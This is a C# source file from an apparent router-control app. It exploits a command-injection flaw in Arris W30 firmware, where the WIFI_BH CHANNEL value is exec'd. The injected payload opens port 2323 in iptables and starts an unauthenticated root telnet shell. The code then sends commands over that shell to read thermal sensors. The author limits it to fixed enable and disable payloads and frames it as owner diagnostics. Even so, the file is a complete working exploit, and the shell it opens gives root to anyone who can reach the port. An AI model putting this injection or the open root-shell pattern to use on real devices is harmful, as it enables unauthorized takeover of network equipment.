using System.IO;
using System.Net.Sockets;
using System.Text;
using System.Text.Json.Nodes;
using System.Text.RegularExpressions;

namespace ArrisControl;

/// <summary>
/// Root shell access for the W30 units through the known WIFI_BH CHANNEL injection
/// (usr/lca/MobAppOperation.php -&gt; TuneUsingDriverCalls, which exec()s the CHANNEL value).
/// Only the two fixed payloads below are ever sent, and <see cref="ValidateRootBody"/>
/// re-checks the exact envelope before anything leaves the app. Every payload carries the
/// verified restore tail (wl -i wl0 dfs_ap_move 100/160); the firmware then runs
/// `acs_cli2 -i wl0 mode 2` itself, which is the documented second half of the restore.
/// </summary>
internal static class RootAccess
{
    public const int ShellPort = 2323;
    const string Restore = ";wl -i wl0 dfs_ap_move 100/160 #";

    /// <summary>
    /// Opens the firewall for 2323 and starts utelnetd with a root shell. The shell is daemonized
    /// (-d): without it the PHP exec() that carries this payload blocks for as long as the shell
    /// lives, the LCA request never returns, and the listener disappears with that exec context -
    /// which is why the shell (and the temperature read) used to need several attempts.
    /// </summary>
    public const string EnablePayload =
        "iptables -I INPUT 1 -p tcp --dport 2323 -j ACCEPT;/usr/sbin/utelnetd -d -l /bin/sh -p 2323 >/dev/null 2>&1 </dev/null";

    /// <summary>Removes the firewall rule and stops the shell server.</summary>
    public const string DisablePayload =
        "iptables -D INPUT -p tcp --dport 2323 -j ACCEPT;pkill -f utelnetd";

    public static string BuildBody(string payload)
    {
        var channel = "100;" + payload + Restore;
        return new JsonObject
        {
            ["REQUEST"] = new JsonObject
            {
                ["OPERTYPE"] = "MODIFY",
                ["WIFI_BH"] = new JsonObject
                {
                    ["WLSET"] = "DRIVER",
                    ["BANDWIDTH"] = "20 MHz",
                    ["CHANNEL"] = channel,
                },
            },
        }.ToJsonString();
    }

    /// <summary>
    /// Accepts only the two exact known bodies. Anything else - including a hand-edited
    /// payload - is refused, so the transport allowlist can admit this one narrow case.
    /// </summary>
    public static void ValidateRootBody(string body)
    {
        if (body != BuildBody(EnablePayload) && body != BuildBody(DisablePayload))
            throw new RouterException("Unsupported root request; only the fixed enable/disable payloads are allowed.");
    }

    const string PingMarker = "__ROOTPING__";
    const string TempMarker = "__ROOTTEMP__";

    /// <summary>Maximum bytes retained from one shell reply; a runaway command cannot exhaust memory.</summary>
    const int ReplyLimit = 64 * 1024;

    /// <summary>
    /// True when the unit answers as a shell, not merely when a socket accepts. A TCP connect
    /// succeeds against a listener whose single shell slot is busy or already gone, which made the
    /// old check report "root shell available" for a shell that never replied.
    /// </summary>
    public static async Task<bool> IsRootOpenAsync(string host, CancellationToken token = default)
    {
        using var timeout = CancellationTokenSource.CreateLinkedTokenSource(token);
        timeout.CancelAfter(TimeSpan.FromSeconds(4));
        try
        {
            using var tcp = new TcpClient { ReceiveTimeout = 3000, SendTimeout = 2000 };
            await tcp.ConnectAsync(host, ShellPort, timeout.Token);
            await using var stream = tcp.GetStream();
            await DrainPromptAsync(stream, timeout.Token);
            await stream.WriteAsync(Encoding.ASCII.GetBytes("echo " + PingMarker + "\n"), timeout.Token);
            return (await ReadUntilAsync(stream, PingMarker, timeout.Token)).Contains(PingMarker, StringComparison.Ordinal);
        }
        catch (Exception ex) when (ex is SocketException or IOException or OperationCanceledException
            or TaskCanceledException or ObjectDisposedException or ArgumentOutOfRangeException)
        {
            return false;
        }
    }

    /// <summary>
    /// Waits briefly for the shell banner/prompt so the first command is not written before the pty
    /// is ready. Reads until no new byte arrives for <paramref name="quietMs"/> or the deadline passes.
    /// </summary>
    static async Task DrainPromptAsync(NetworkStream stream, CancellationToken token)
    {
        var buffer = new byte[512];
        var deadline = DateTime.UtcNow.AddMilliseconds(700);
        while (DateTime.UtcNow < deadline)
        {
            token.ThrowIfCancellationRequested();
            try
            {
                var read = stream.ReadAsync(buffer, token).AsTask();
                var finished = await Task.WhenAny(read, Task.Delay(120, token));
                if (finished != read) break; // quiet: no more banner bytes
                if (await read <= 0) break;
            }
            catch (IOException) { break; }
        }
    }

    /// <summary>Reads until the marker, the deadline or the reply cap; returns whatever arrived.</summary>
    static async Task<string> ReadUntilAsync(NetworkStream stream, string marker, CancellationToken token)
    {
        var text = new StringBuilder();
        var buffer = new byte[1024];
        while (text.Length < ReplyLimit)
        {
            token.ThrowIfCancellationRequested();
            int count;
            try { count = await stream.ReadAsync(buffer, token); }
            catch (IOException) { break; }
            if (count == 0) break;
            text.Append(Encoding.ASCII.GetString(buffer, 0, count));
            if (text.ToString().Contains(marker, StringComparison.Ordinal)) break;
        }
        return text.ToString();
    }

    /// <summary>
    /// Runs a one-shot thermal read over the root shell and returns (zone, °C) pairs.
    /// Retries the whole read up to three times: the shell can be reachable but slow to spawn
    /// (busy slot, banner race), and a single lost command used to require another tap.
    /// Throws <see cref="RouterException"/> when the shell is unreachable or returns nothing usable.
    /// </summary>
    public static async Task<List<(string Zone, double Celsius)>> ReadTemperaturesAsync(string host, CancellationToken token = default)
    {
        const string zonesCommand =
            "for z in /sys/class/thermal/thermal_zone*; do echo \"$(cat $z/type 2>/dev/null) $(cat $z/temp 2>/dev/null)\"; done; echo ";

        RouterException? last = null;
        for (var attempt = 0; attempt < 3; attempt++)
        {
            token.ThrowIfCancellationRequested();
            using var timeout = CancellationTokenSource.CreateLinkedTokenSource(token);
            timeout.CancelAfter(TimeSpan.FromSeconds(8));
            try
            {
                using var tcp = new TcpClient { ReceiveTimeout = 4000, SendTimeout = 3000 };
                try { await tcp.ConnectAsync(host, ShellPort, timeout.Token); }
                catch (Exception ex) when (ex is SocketException or OperationCanceledException or TaskCanceledException)
                {
                    throw new RouterException($"No root shell on {host}:{ShellPort}. Enable it first.", "RootShellClosed");
                }

                await using var stream = tcp.GetStream();
                await DrainPromptAsync(stream, timeout.Token);

                // Confirm a live shell before the real command: a connected-but-silent slot would
                // otherwise swallow the read and surface as "no thermal zone".
                await stream.WriteAsync(Encoding.ASCII.GetBytes("echo " + PingMarker + "\n"), timeout.Token);
                if (!(await ReadUntilAsync(stream, PingMarker, timeout.Token)).Contains(PingMarker, StringComparison.Ordinal))
                    throw new RouterException("The root shell accepted the connection but did not answer.", "RootShellSilent");

                await stream.WriteAsync(Encoding.ASCII.GetBytes(zonesCommand + TempMarker + "\n"), timeout.Token);
                var reply = await ReadUntilAsync(stream, TempMarker, timeout.Token);
                var result = new List<(string, double)>();
                foreach (Match line in Regex.Matches(reply, "(?m)^\\s*([A-Za-z0-9_.\\-]+)\\s+(-?\\d{4,7})\\s*$"))
                {
                    if (double.TryParse(line.Groups[2].Value, System.Globalization.NumberStyles.Integer, System.Globalization.CultureInfo.InvariantCulture, out var milli)
                        && milli is > 3000 and < 150000)
                        result.Add((line.Groups[1].Value, Math.Round(milli / 1000.0, 1)));
                }
                if (result.Count > 0) return result;
                last = new RouterException("The shell answered but no thermal zone was readable.", "NoThermalZones");
            }
            catch (RouterException ex) when (ex.Code is "RootShellSilent" or "NoThermalZones")
            {
                last = ex;
            }
            catch (Exception ex) when (ex is OperationCanceledException or TaskCanceledException or IOException or ObjectDisposedException)
            {
                if (token.IsCancellationRequested) throw;
                last = new RouterException("The root shell did not answer in time.", "RootShellTimeout");
            }

            await Task.Delay(250 * (attempt + 1), token);
        }
        throw last ?? new RouterException("The root shell did not answer.", "RootShellTimeout");
    }
}
